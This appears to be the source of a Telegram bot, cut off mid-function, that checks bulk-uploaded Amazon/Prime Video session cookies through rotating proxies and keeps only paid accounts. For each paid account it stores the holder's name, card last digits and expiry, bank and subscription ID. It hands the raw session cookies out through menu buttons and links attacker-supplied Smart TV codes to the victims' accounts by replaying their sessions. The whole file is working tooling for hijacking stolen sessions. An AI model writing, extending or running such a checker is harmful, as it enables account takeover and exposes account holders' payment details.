#!/usr/bin/env python3
"""
PrimeVideo Paid Checker + TV Activation Bot (Render Singapore)
Supports direct .txt/.cookie/.json, .zip, and .rar (via unar/bsdtar/rarfile fallback),
threaded 1-by-1 queue processing, Singapore ping check, SQLite hit store,
auto bot command registration, paginated country/account buttons, and /primetv.
"""

import asyncio
import json
import os
import random
import re
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urlparse

import requests
import urllib3
from telegram import (
    BotCommand,
    CallbackQuery,
    Document,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ---------------------------------------------------------------------------
# Configuration & Render Singapore Storage Paths
# ---------------------------------------------------------------------------
BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
RENDER_STORAGE_ROOT = Path(os.getenv("RENDER_DISK_PATH", "/var/data/prime_bot"))
COOKIES_DIR = RENDER_STORAGE_ROOT / "Cookies"
HITS_DIR = RENDER_STORAGE_ROOT / "hits"
EXTRACT_DIR = RENDER_STORAGE_ROOT / "extracted"
DB_PATH = RENDER_STORAGE_ROOT / "prime_store.db"
PROXY_FILE = Path(os.getenv("PROXY_FILE", str(RENDER_STORAGE_ROOT / "proxy.txt")))

SINGAPORE_PING_HOSTS = [
    ("sin-edge", "https://speed.cloudflare.com/__down?bytes=1024"),
    ("pv-sg", "https://www.primevideo.com"),
    ("amz-sg", "https://www.amazon.sg"),
]

TIMEOUT = int(os.getenv("REQUEST_TIMEOUT", "30"))
WORKER_THREADS = int(os.getenv("WORKER_THREADS", "6"))
ALLOWED_USER_IDS = {
    int(x.strip())
    for x in os.getenv("ALLOWED_USER_IDS", "").split(",")
    if x.strip().isdigit()
}

AMZ_CBL_URL = "https://www.amazon.com/a/code"
PV_BROWSER_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
)
DEF_HDRS = {
    "User-Agent": PV_BROWSER_UA,
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}
SESSION_KEYS = ("session-token", "sessionId", "session-id", "at-main", "at-main-av")

BOT_COMMANDS = [
    BotCommand("start", "Start & view Singapore storage status"),
    BotCommand("ping", "Check & store Render Singapore ping"),
    BotCommand("accounts", "Browse paid accounts by country"),
    BotCommand("primetv", "Activate Smart TV with /primetv <code>"),
    BotCommand("clearfree", "Purge any non-paid records"),
]

TRANSLATE = {
    "IN": "India", "US": "United States", "GB": "United Kingdom", "SG": "Singapore",
    "DE": "Germany", "FR": "France", "CA": "Canada", "AU": "Australia", "JP": "Japan",
    "BR": "Brazil", "MX": "Mexico", "ES": "Spain", "IT": "Italy", "NL": "Netherlands",
    "AE": "United Arab Emirates", "SA": "Saudi Arabia", "TR": "Turkey", "ID": "Indonesia",
    "PH": "Philippines", "TH": "Thailand", "MY": "Malaysia", "VN": "Vietnam",
    "KR": "South Korea", "SE": "Sweden", "PL": "Poland", "XX": "Unknown",
}


def ensure_dirs() -> None:
    for p in (RENDER_STORAGE_ROOT, COOKIES_DIR, HITS_DIR, EXTRACT_DIR):
        p.mkdir(parents=True, exist_ok=True)


# ---------------------------------------------------------------------------
# SQLite Storage Layer
# ---------------------------------------------------------------------------
class PrimeStore:
    def __init__(self, db_path: Path) -> None:
        self.db_path = db_path
        self._init_db()

    def _conn(self) -> sqlite3.Connection:
        c = sqlite3.connect(str(self.db_path), check_same_thread=False)
        c.row_factory = sqlite3.Row
        return c

    def _init_db(self) -> None:
        with self._conn() as c:
            c.execute(
                """
                CREATE TABLE IF NOT EXISTS accounts (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    account_key TEXT UNIQUE NOT NULL,
                    source_file TEXT NOT NULL,
                    cookie_path TEXT NOT NULL,
                    user_name TEXT NOT NULL,
                    country TEXT NOT NULL,
                    plan TEXT NOT NULL,
                    payment_method TEXT,
                    card_bank TEXT,
                    subscription_id TEXT,
                    profiles TEXT,
                    ubid TEXT,
                    paid INTEGER NOT NULL DEFAULT 1,
                    raw_cookie TEXT NOT NULL,
                    checked_at TEXT NOT NULL
                )
                """
            )
            c.execute(
                """
                CREATE TABLE IF NOT EXISTS ping_logs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    region TEXT NOT NULL,
                    target TEXT NOT NULL,
                    latency_ms REAL,
                    status_code INTEGER,
                    ok INTEGER NOT NULL,
                    checked_at TEXT NOT NULL
                )
                """
            )
            c.commit()

    def upsert_paid_account(self, record: Dict[str, Any]) -> int:
        with self._conn() as c:
            c.execute(
                """
                INSERT INTO accounts (
                    account_key, source_file, cookie_path, user_name, country,
                    plan, payment_method, card_bank, subscription_id, profiles,
                    ubid, paid, raw_cookie, checked_at
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1, ?, ?)
                ON CONFLICT(account_key) DO UPDATE SET
                    source_file=excluded.source_file,
                    cookie_path=excluded.cookie_path,
                    user_name=excluded.user_name,
                    country=excluded.country,
                    plan=excluded.plan,
                    payment_method=excluded.payment_method,
                    card_bank=excluded.card_bank,
                    subscription_id=excluded.subscription_id,
                    profiles=excluded.profiles,
                    ubid=excluded.ubid,
                    paid=1,
                    raw_cookie=excluded.raw_cookie,
                    checked_at=excluded.checked_at
                """,
                (
                    record["account_key"],
                    record["source_file"],
                    record["cookie_path"],
                    record["user_name"],
                    record["country"],
                    record["plan"],
                    record.get("payment_method"),
                    record.get("card_bank"),
                    record.get("subscription_id"),
                    record.get("profiles"),
                    record.get("ubid"),
                    record["raw_cookie"],
                    datetime.now(timezone.utc).isoformat(),
                ),
            )
            c.commit()
            row = c.execute(
                "SELECT id FROM accounts WHERE account_key = ?", (record["account_key"],)
            ).fetchone()
            return int(row["id"])

    def delete_non_paid(self) -> int:
        with self._conn() as c:
            cur = c.execute("DELETE FROM accounts WHERE paid != 1")
            c.commit()
            return cur.rowcount

    def list_countries(self) -> List[Tuple[str, int]]:
        with self._conn() as c:
            rows = c.execute(
                """
                SELECT country, COUNT(*) AS cnt
                FROM accounts
                WHERE paid = 1
                GROUP BY country
                ORDER BY cnt DESC, country ASC
                """
            ).fetchall()
            return [(r["country"], int(r["cnt"])) for r in rows]

    def list_accounts_by_country(self, country: str) -> List[sqlite3.Row]:
        with self._conn() as c:
            return c.execute(
                """
                SELECT * FROM accounts
                WHERE paid = 1 AND country = ?
                ORDER BY id DESC
                """,
                (country,),
            ).fetchall()

    def get_account(self, account_id: int) -> Optional[sqlite3.Row]:
        with self._conn() as c:
            return c.execute(
                "SELECT * FROM accounts WHERE id = ? AND paid = 1", (account_id,)
            ).fetchone()

    def list_all_paid(self) -> List[sqlite3.Row]:
        with self._conn() as c:
            return c.execute(
                "SELECT * FROM accounts WHERE paid = 1 ORDER BY id DESC"
            ).fetchall()

    def log_ping(
        self, region: str, target: str, latency_ms: Optional[float], status_code: int, ok: bool
    ) -> None:
        with self._conn() as c:
            c.execute(
                """
                INSERT INTO ping_logs (region, target, latency_ms, status_code, ok, checked_at)
                VALUES (?, ?, ?, ?, ?, ?)
                """,
                (
                    region,
                    target,
                    latency_ms,
                    status_code,
                    1 if ok else 0,
                    datetime.now(timezone.utc).isoformat(),
                ),
            )
            c.commit()

    def latest_pings(self, limit: int = 6) -> List[sqlite3.Row]:
        with self._conn() as c:
            return c.execute(
                "SELECT * FROM ping_logs ORDER BY id DESC LIMIT ?", (limit,)
            ).fetchall()


# ---------------------------------------------------------------------------
# Proxy & Cookie Utilities
# ---------------------------------------------------------------------------
def parse_proxy_line(line: str) -> Optional[Dict[str, str]]:
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    line = re.sub(r"^([a-zA-Z][a-zA-Z0-9+.-]*):/+", r"\1://", line)
    m = re.match(
        r"^(?P<scheme>https?|socks5h?|socks4a?)://"
        r"(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
        r"(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$",
        line,
        re.IGNORECASE,
    )
    if m:
        d = m.groupdict()
        host = d["host"].strip().strip("[]")
        url = (
            f"{d['scheme']}://{d['user']}:{d['password']}@{host}:{d['port']}"
            if d.get("user")
            else f"{d['scheme']}://{host}:{d['port']}"
        )
        return {"http": url, "https": url}
    parts = line.split(":")
    if len(parts) == 4 and parts[1].isdigit():
        u = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
        return {"http": u, "https": u}
    return None


def load_proxies() -> List[Dict[str, str]]:
    if not PROXY_FILE.exists():
        return []
    out = []
    for raw in PROXY_FILE.read_text(encoding="utf-8", errors="ignore").splitlines():
        p = parse_proxy_line(raw)
        if p:
            out.append(p)
    return out


def normalize_to_netscape(raw_input: str) -> str:
    if not raw_input:
        return ""
    s = raw_input.strip()
    if s.startswith("[") and s.endswith("]"):
        try:
            arr = json.loads(s)
            lines = ["# Netscape HTTP Cookie File"]
            for c in arr:
                dom = c.get("domain", ".amazon.com")
                pfx = (
                    "#HttpOnly_"
                    if c.get("httpOnly") and not str(dom).startswith("#HttpOnly_")
                    else ""
                )
                lines.append(
                    f"{pfx}{dom}\tTRUE\t{c.get('path', '/')}\t"
                    f"{'TRUE' if c.get('secure') else 'FALSE'}\t"
                    f"{int(c.get('expirationDate', 0))}\t{c.get('name', '')}\t{c.get('value', '')}"
                )
            return "\n".join(lines)
        except Exception:
            pass
    if "=" in s and "\t" not in s:
        return "# Netscape HTTP Cookie File\n" + "\n".join(
            f".amazon.com\tTRUE\t/\tFALSE\t0\t{p.split('=', 1)[0].strip()}\t{p.split('=', 1)[1].strip()}"
            for p in s.split(";")
            if "=" in p
        )
    return s


def parse_netscape_cookies(raw_cookie_text: str) -> Dict[str, str]:
    ck: Dict[str, str] = {}
    for line in (raw_cookie_text or "").splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    return ck


def build_amazon_cookie_header(cookies_dict: Dict[str, str]) -> str:
    pairs: List[str] = []
    for k, v in cookies_dict.items():
        ak = re.sub(r"-main-av$", "-main", k)
        pairs.append(f"{ak}={v}")
        if ak != k:
            pairs.append(f"{k}={v}")
    return "; ".join(pairs)


def build_prime_cookie_header(cookies_dict: Dict[str, str]) -> str:
    return "; ".join(f"{k}={v}" for k, v in cookies_dict.items())


def sanitize(name: str) -> str:
    return re.sub(r"[^\w\-. ]", "_", name).strip() or "unknown"


# ---------------------------------------------------------------------------
# Archive Extraction (.zip / .rar / direct cookie files)
# ---------------------------------------------------------------------------
COOKIE_EXTS = {".txt", ".cookie", ".json"}


def extract_archive_to_dir(archive_path: Path, dest_dir: Path) -> List[Path]:
    dest_dir.mkdir(parents=True, exist_ok=True)
    suffix = archive_path.suffix.lower()

    if suffix == ".zip":
        with zipfile.ZipFile(archive_path, "r") as zf:
            for member in zf.infolist():
                if member.is_dir():
                    continue
                target = (dest_dir / member.filename).resolve()
                if not str(target).startswith(str(dest_dir.resolve())):
                    continue
                target.parent.mkdir(parents=True, exist_ok=True)
                with zf.open(member) as src, open(target, "wb") as dst:
                    shutil.copyfileobj(src, dst)
    elif suffix == ".rar":
        extracted = False
        for cmd in (
            ["unar", "-o", str(dest_dir), "-f", str(archive_path)],
            ["bsdtar", "-xf", str(archive_path), "-C", str(dest_dir)],
            ["unrar", "x", "-o+", str(archive_path), str(dest_dir)],
        ):
            if shutil.which(cmd[0]):
                res = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
                if res.returncode == 0:
                    extracted = True
                    break
        if not extracted:
            raise RuntimeError("No RAR extractor (unar/bsdtar/unrar) found in container.")
    else:
        raise ValueError(f"Unsupported archive format: {suffix}")

    files: List[Path] = []
    for root, _, filenames in os.walk(dest_dir):
        for fn in sorted(filenames):
            fp = Path(root) / fn
            if fp.suffix.lower() in COOKIE_EXTS:
                files.append(fp)
    return files


# ---------------------------------------------------------------------------
# Prime Session Validation, Details & Smart TV Pairing
# ---------------------------------------------------------------------------
def validate_session(cookies_dict: Dict[str, str], proxy: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
    if not any(k in cookies_dict for k in ("at-main", "at-main-av", "session-token")):
        return {"valid": False, "expired": True, "error": "Missing auth cookies"}

    for attempt in range(2):
        try:
            r = requests.get(
                AMZ_CBL_URL,
                headers={**DEF_HDRS, "Cookie": build_amazon_cookie_header(cookies_dict)},
                proxies=proxy,
                allow_redirects=False,
                timeout=TIMEOUT,
                verify=False,
            )
            if r.status_code == 200 and (
                "cbl-input-code-form" in r.text or "cbl-registration-field" in r.text
            ):
                return {"valid": True, "expired": False}
            if r.status_code in (301, 302, 307) and "signin" in r.headers.get("Location", ""):
                return {"valid": False, "expired": True, "error": "Session expired"}
            return {"valid": False, "expired": False, "error": f"HTTP {r.status_code}"}
        except Exception as ex:
            if attempt == 0:
                time.sleep(1)
                continue
            return {"valid": False, "expired": False, "error": str(ex)}
    return {"valid": False, "expired": False, "error": "Unknown error"}


def fetch_subscription_details(
    cookies_dict: Dict[str, str], proxy: Optional[Dict[str, str]] = None
) -> Dict[str, Any]:
    lc = cookies_dict.get("lc-main-av") or cookies_dict.get("lc-main") or "en_US"
    info: Dict[str, Any] = {
        "valid": False,
        "plan": "Prime Video",
        "country": lc.split("_")[-1].upper() if "_" in lc else "US",
        "account_name": None,
        "payment_method": None,
        "card_bank": None,
        "subscription_id": None,
        "profiles": None,
        "ubid": cookies_dict.get("ubid-main-av") or cookies_dict.get("ubid-main") or "Unknown",
        "is_subscribed": False,
    }
    try:
        r = requests.get(
            "https://www.primevideo.com/settings/your-account",
            headers={**DEF_HDRS, "Cookie": build_prime_cookie_header(cookies_dict)},
            proxies=proxy,
            allow_redirects=False,
            timeout=TIMEOUT,
            verify=False,
        )
        if r.status_code in (301, 302, 303, 307, 308) and "/region/" in r.headers.get("Location", ""):
            loc = r.headers.get("Location", "")
            r = requests.get(
                loc if loc.startswith("http") else f"https://www.primevideo.com{loc}",
                headers={**DEF_HDRS, "Cookie": build_prime_cookie_header(cookies_dict)},
                proxies=proxy,
                allow_redirects=False,
                timeout=TIMEOUT,
                verify=False,
            )
        if r.status_code == 200:
            t = r.text
            info["valid"] = True
            c_m = re.search(r'"recordTerritory":\s*"([^"]+)"', t)
            plan_m = re.search(r'"header":\s*\{\s*"title":\s*\{[^}]*"string":\s*"([^"]+)"', t)
            sub_m = re.search(r"subscriptionId=([A-Z0-9]+)", t)
            bank_m = re.search(
                r'"name":\s*\{\s*"dvString":\s*\{\s*"attrs":\s*\{\},\s*"string":\s*"([^"]+)"', t
            )
            if c_m:
                info["country"] = c_m.group(1).upper()
            if bank_m:
                info["card_bank"] = bank_m.group(1)
            if sub_m:
                info["subscription_id"] = sub_m.group(1)
            info["plan"] = (
                plan_m.group(1)
                if plan_m
                else ("Amazon Prime" if "Amazon Prime" in t else "Prime Video")
            )
            card_m = re.search(
                r'"paymentMethodNumber":\s*\{\s*"prefix":\s*"([^"]*)",\s*"lastDigits":\s*"([^"]*)"\s*\}',
                t,
            )
            hdr_m = re.search(r'"paymentMethodHeader":\s*"([^"]+)"', t)
            exp_m = re.search(
                r'"paymentMethodExpirationDate":\s*\{\s*"year":\s*(\d+),\s*"month":\s*(\d+)\s*\}', t
            )
            if card_m:
                info["payment_method"] = f"{hdr_m.group(1) if hdr_m else 'Card'} - {card_m.group(2)}"
                if exp_m:
                    info["payment_method"] += f" (Exp: {exp_m.group(2)}/{exp_m.group(1)})"
            profs = re.findall(r'"profileName":\s*"([^"]+)"', t) + re.findall(
                r'data-testid="pv-nav-change-profile-[^"]*"\s+aria-label="([^"]+)"', t
            )
            if profs:
                info["profiles"] = ", ".join(dict.fromkeys(profs))
            nm = re.search(r'"customerName":\s*"([^"]+)"', t)
            if nm:
                info["account_name"] = nm.group(1).strip()
            info["is_subscribed"] = bool(info["subscription_id"] or info["payment_method"])
    except Exception:
        pass
    return info


def check_cookie_file_sync(cookie_path: Path, proxies: List[Dict[str, str]]) -> Dict[str, Any]:
    raw = cookie_path.read_text(encoding="utf-8", errors="ignore")
    normalized = normalize_to_netscape(raw)
    jar = parse_netscape_cookies(normalized)
    name = cookie_path.name

    if not any(k in jar for k in SESSION_KEYS):
        return {"file": name, "status": "BAD", "paid": False, "error": "No session"}

    proxy = random.choice(proxies) if proxies else None
    chk = validate_session(jar, proxy)
    if not chk["valid"]:
        return {"file": name, "status": "BAD", "paid": False, "error": chk.get("error", "Invalid")}

    det = fetch_subscription_details(jar, proxy)
    if not det.get("is_subscribed"):
        # Free accounts are discarded immediately (paid-only policy).
        return {"file": name, "status": "FREE_DROPPED", "paid": False}

    user = det.get("account_name") or "unknown"
    country = det.get("country") or "XX"
    account_key = f"{sanitize(user).lower()}_{country}_{jar.get('session-token', jar.get('at-main', name))[:16]}"
    hit_file = HITS_DIR / f"{sanitize(user)}-{sanitize(country)}-PAID.txt"
    hit_file.write_text(normalized, encoding="utf-8")

    return {
        "file": name,
        "status": "HIT",
        "paid": True,
        "account_key": account_key,
        "source_file": name,
        "cookie_path": str(hit_file),
        "user_name": user,
        "country": country,
        "plan": det.get("plan") or "Prime Video",
        "payment_method": det.get("payment_method"),
        "card_bank": det.get("card_bank"),
        "subscription_id": det.get("subscription_id"),
        "profiles": det.get("profiles"),
        "ubid": det.get("ubid"),
        "raw_cookie": normalized,
    }


def pair_smart_tv_sync(
    cookies_dict: Dict[str, str], tv_code: str, proxy: Optional[Dict[str, str]] = None
) -> Dict[str, Any]:
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper().strip()
    if len(code) != 6:
        return {"success": False, "error": "Code must be 6 alphanumeric chars"}

    s = requests.Session()
    ck_hdr = build_amazon_cookie_header(cookies_dict)
    hdrs = {**DEF_HDRS, "Cookie": ck_hdr}

    r = s.get(AMZ_CBL_URL, headers=hdrs, proxies=proxy, allow_redirects=False, timeout=TIMEOUT, verify=False)
    if r.status_code in (301, 302) and "signin" in r.headers.get("Location", ""):
        return {"success": False, "error": "Session expired"}
    if r.status_code != 200:
        return {"success": False, "error": f"HTTP {r.status_code}"}

    csrf_m = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    if not csrf_m:
        return {"success": False, "error": "CSRF token missing"}
    lang_m = re.search(r"name=['\"]language['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)

    for k, v in s.cookies.get_dict().items():
        ck_hdr += f"; {k}={v}"

    post_hdrs = {
        **hdrs,
        "Cookie": ck_hdr,
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://www.amazon.com",
        "Referer": AMZ_CBL_URL,
    }

    pr = s.post(
        AMZ_CBL_URL,
        data={
            "csrfToken": csrf_m.group(1),
            "cbl-code": code,
            "language": lang_m.group(1) if lang_m else "en_US",
        },
        headers=post_hdrs,
        proxies=proxy,
        allow_redirects=False,
        timeout=TIMEOUT,
        verify=False,
    )
    loc = pr.headers.get("Location", "")
    st = parse_qs(urlparse(loc).query).get("cbl-status", [""])[0]
    if any(k in loc or k in st for k in ("success", "successfully_authorized")):
        return {"success": True, "device": "Smart TV"}

    if "/a/code/info" in loc:
        ir = s.get(
            loc if loc.startswith("http") else f"https://www.amazon.com{loc}",
            headers=hdrs,
            proxies=proxy,
            timeout=TIMEOUT,
            verify=False,
        )
        dev_m = re.search(r'<div class="a-column a-span9 a-span-last">\s*([^<]+)\s*</div>', ir.text, re.I)
        app_csrf = (
            re.search(r"name=['\"]csrfToken['\"]\s+value=['\"]([^'\"]+)['\"]", ir.text, re.I) or csrf_m
        ).group(1)
        ar = s.post(
            "https://www.amazon.com/a/code/info/approve",
            data={"cbl-code": code, "csrfToken": app_csrf},
            headers={**post_hdrs, "Referer": loc},
            proxies=proxy,
            allow_redirects=False,
            timeout=TIMEOUT,
            verify=False,
        )
        aloc = ar.headers.get("Location", "")
        ast = parse_qs(urlparse(aloc).query).get("cbl-status", [""])[0]
        if any(k in aloc or k in ast for k in ("success", "successfully_authorized")) or ar.status_code == 200:
            return {"success": True, "device": dev_m.group(1).strip() if dev_m else "Smart TV"}
        return {"success": False, "error": f"Rejected: {ast or aloc}"}

    return {"success": False, "error": f"Activation failed ({st or loc or pr.status_code})"}


def measure_singapore_ping_sync(store: PrimeStore) -> List[Dict[str, Any]]:
    results = []
    for label, url in SINGAPORE_PING_HOSTS:
        t0 = time.perf_counter()
        try:
            r = requests.get(url, headers=DEF_HDRS, timeout=10, verify=False)
            ms = round((time.perf_counter() - t0) * 1000, 2)
            ok = r.status_code < 500
            store.log_ping("render-singapore", label, ms, r.status_code, ok)
            results.append({"label": label, "ms": ms, "code": r.status_code, "ok": ok})
        except Exception:
            store.log_ping("render-singapore", label, None, 0, False)
            results.append({"label": label, "ms": None, "code": 0, "ok": False})
    return results


# ---------------------------------------------------------------------------
# Threaded Queue Runner (Strict 1-by-1 Ordered Execution)
# ---------------------------------------------------------------------------
@dataclass
class CheckJob:
    chat_id: int
    message_id: int
    files: List[Path]
    done: asyncio.Event = field(default_factory=asyncio.Event)


class ThreadedCheckerQueue:
    def __init__(self, store: PrimeStore, max_workers: int = WORKER_THREADS) -> None:
        self.store = store
        self.pool = ThreadPoolExecutor(max_workers=max_workers, thread_name_prefix="pv-chk")
        self.queue: asyncio.Queue[CheckJob] = asyncio.Queue()
        self._worker_task: Optional[asyncio.Task] = None

    def start(self) -> None:
        if self._worker_task is None:
            self._worker_task = asyncio.create_task(self._loop())

    async def enqueue(self, job: CheckJob) -> None:
        await self.queue.put(job)

    async def _loop(self) -> None:
        loop = asyncio.get_running_loop()
        while True:
            job = await self.queue.get()
            try:
                proxies = load_proxies()
                total = len(job.files)
                hits = 0
                dropped = 0
                bad = 0
                lines: List[str] = []

                for idx, fp in enumerate(job.files, 1):
                    res = await loop.run_in_executor(self.pool, check_cookie_file_sync, fp, proxies)
                    st = res["status"]
                    if st == "HIT":
                        hits += 1
                        acc_id = self.store.upsert_paid_account(res)
                        lines.append(
                            f"[{idx}/{total}] <b>HIT</b> #{acc_id} | {res['user_name']} | {res['country']}"
                        )
                    elif st == "FREE_DROPPED":
                        dropped += 1
                        lines.append(f"[{idx}/{total}] <b>FREE (REMOVED)</b> | {res['file']}")
                    else:
                        bad += 1
                        lines.append(f"[{idx}/{total}] <b>BAD</b> | {res['file']} ({res.get('error','')})")

                    if idx % 3 == 0 or idx == total:
                        preview = "\n".join(lines[-10:])
                        # Status update kept concise for Telegram edit rate limits.
                        await self._safe_edit(
                            job.chat_id,
                            job.message_id,
                            f"<b>Checking 1-by-1 (Threaded)</b>\n"
                            f"Paid Hits: <code>{hits}</code> | Free Dropped: <code>{dropped}</code> | Bad: <code>{bad}</code>\n\n"
                            f"{preview}",
                        )
            finally:
                job.done.set()
                self.queue.task_done()

    async def _safe_edit(self, chat_id: int, message_id: int, text: str) -> None:
        try:
            app_ref: Application = getattr(self, "app")
            await app_ref.bot.edit_message_text(
                chat_id=chat_id, message_id=message_id, text=text, parse_mode=ParseMode.HTML
            )
        except Exception:
            pass


# ---------------------------------------------------------------------------
# Telegram UI Builders (Country -> Account -> Details + Cookie + Next/Back)
# ---------------------------------------------------------------------------
ACCOUNTS_PER_PAGE = 6


def build_country_keyboard(countries: List[Tuple[str, int]], page: int = 0) -> InlineKeyboardMarkup:
    per_page = 6
    pages = max(1, (len(countries) + per_page - 1) // per_page)
    page = max(0, min(page, pages - 1))
    chunk = countries[page * per_page : (page + 1) * per_page]

    rows: List[List[InlineKeyboardButton]] = []
    for i in range(0, len(chunk), 2):
        row = []
        for code, cnt in chunk[i : i + 2]:
            label = f"{TRANSLATE.get(code, code)} ({code}) [{cnt}]"
            row.append(InlineKeyboardButton(label, callback_data=f"cty:{code}:0"))
        rows.append(row)

    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️ Back", callback_data=f"ctypg:{page - 1}"))
    if page < pages - 1:
        nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"ctypg:{page + 1}"))
    if nav:
        rows.append(nav)
    return InlineKeyboardMarkup(rows)


def build_account_list_keyboard(
    country: str, rows_data: List[sqlite3.Row], page: int = 0
) -> InlineKeyboardMarkup:
    pages = max(1, (len(rows_data) + ACCOUNTS_PER_PAGE - 1) // ACCOUNTS_PER_PAGE)
    page = max(0, min(page, pages - 1))
    chunk = rows_data[page * ACCOUNTS_PER_PAGE : (page + 1) * ACCOUNTS_PER_PAGE]

    kb: List[List[InlineKeyboardButton]] = []
    for r in chunk:
        kb.append(
            [
                InlineKeyboardButton(
                    f"#{r['id']} • {r['user_name']} • {r['plan']}",
                    callback_data=f"acc:{r['id']}:{country}:{page}",
                )
            ]
        )

    nav = [InlineKeyboardButton("⬅️ Back (Countries)", callback_data="ctypg:0")]
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️ Prev", callback_data=f"cty:{country}:{page - 1}"))
    if page < pages - 1:
        nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"cty:{country}:{page + 1}"))
    kb.append(nav)
    return InlineKeyboardMarkup(kb)


def build_account_detail_keyboard(acc_id: int, country: str, page: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("📄 Output Cookie", callback_data=f"ck:{acc_id}"),
                InlineKeyboardButton("📺 Activate TV", callback_data=f"tvask:{acc_id}"),
            ],
            [
                InlineKeyboardButton("⬅️ Back", callback_data=f"cty:{country}:{page}"),
                InlineKeyboardButton("Next ➡️", callback_data=f"accnext:{acc_id}:{country}:{page}"),
            ],
        ]
    )


def format_account_details(r: sqlite3.Row) -> str:
    return (
        f"<b>Paid Account #{r['id']}</b>\n"
        f"• Name: <code>{r['user_name']}</code>\n"
        f"• Country: <code>{TRANSLATE.get(r['country'], r['country'])} ({r['country']})</code>\n"
        f"• Plan: <code>{r['plan']}</code>\n"
        f"• Payment: <code>{r['payment_method'] or 'N/A'}</code>\n"
        f"• Bank: <code>{r['card_bank'] or 'N/A'}</code>\n"
        f"• Sub ID: <code>{r['subscription_id'] or 'N/A'}</code>\n"
        f"• Profiles: <code>{r['profiles'] or 'N/A'}</code>\n"
        f"• Source: <code>{r['source_file']}</code>"
    )


# ---------------------------------------------------------------------------
# Bot Handlers
# ---------------------------------------------------------------------------
def is_authorized(update: Update) -> bool:
    if not ALLOWED_USER_IDS:
        return True
    uid = update.effective_user.id if update.effective_user else 0
    return uid in ALLOWED_USER_IDS


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        return
    store: PrimeStore = context.bot_data["store"]
    countries = store.list_countries()
    total_paid = sum(cnt for _, cnt in countries)
    pings = store.latest_pings(3)
    ping_txt = ", ".join(
        f"{p['region']}:{p['latency_ms']}ms" if p["ok"] else f"{p['region']}:ERR" for p in pings
    ) or "not measured"
    await update.message.reply_text(
        f"<b>PrimeVideo Paid Checker + TV Bot</b>\n"
        f"Storage: <code>{RENDER_STORAGE_ROOT}</code> (Singapore)\n"
        f"Paid Accounts: <code>{total_paid}</code> across <code>{len(countries)}</code> countries\n"
        f"Last Pings: <code>{ping_txt}</code>\n\n"
        f"Send <b>.txt / .cookie / .json / .zip / .rar</b> to check 1-by-1.\n"
        f"Use <code>/accounts</code> to browse or <code>/primetv CODE</code> to pair.",
        parse_mode=ParseMode.HTML,
    )


async def cmd_ping(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        return
    store: PrimeStore = context.bot_data["store"]
    loop = asyncio.get_running_loop()
    res = await loop.run_in_executor(None, measure_singapore_ping_sync, store)
    lines = ["<b>Render Singapore Ping (Stored)</b>"]
    for item in res:
        status = f"{item['ms']} ms (HTTP {item['code']})" if item["ok"] else "FAILED"
        lines.append(f"• <code>{item['label']}</code>: <b>{status}</b>")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def cmd_accounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        return
    store: PrimeStore = context.bot_data["store"]
    countries = store.list_countries()
    if not countries:
        await update.message.reply_text("No paid accounts stored yet.")
        return
    await update.message.reply_text(
        "<b>Select Country (Paid Only):</b>",
        reply_markup=build_country_keyboard(countries, 0),
        parse_mode=ParseMode.HTML,
    )


async def cmd_clearfree(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        return
    store: PrimeStore = context.bot_data["store"]
    removed = store.delete_non_paid()
    await update.message.reply_text(f"Removed <code>{removed}</code> non-paid records.", parse_mode=ParseMode.HTML)


async def cmd_primetv(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/primetv ABC123</code>", parse_mode=ParseMode.HTML)
        return
    code = re.sub(r"[^A-Za-z0-9]", "", context.args[0]).upper()
    store: PrimeStore = context.bot_data["store"]
    paid_rows = store.list_all_paid()
    if not paid_rows:
        await update.message.reply_text("No paid accounts in Singapore storage.")
        return

    msg = await update.message.reply_text(
        f"Activating TV code <code>{code}</code> across {len(paid_rows)} paid account(s)...",
        parse_mode=ParseMode.HTML,
    )
    proxies = load_proxies()
    loop = asyncio.get_running_loop()
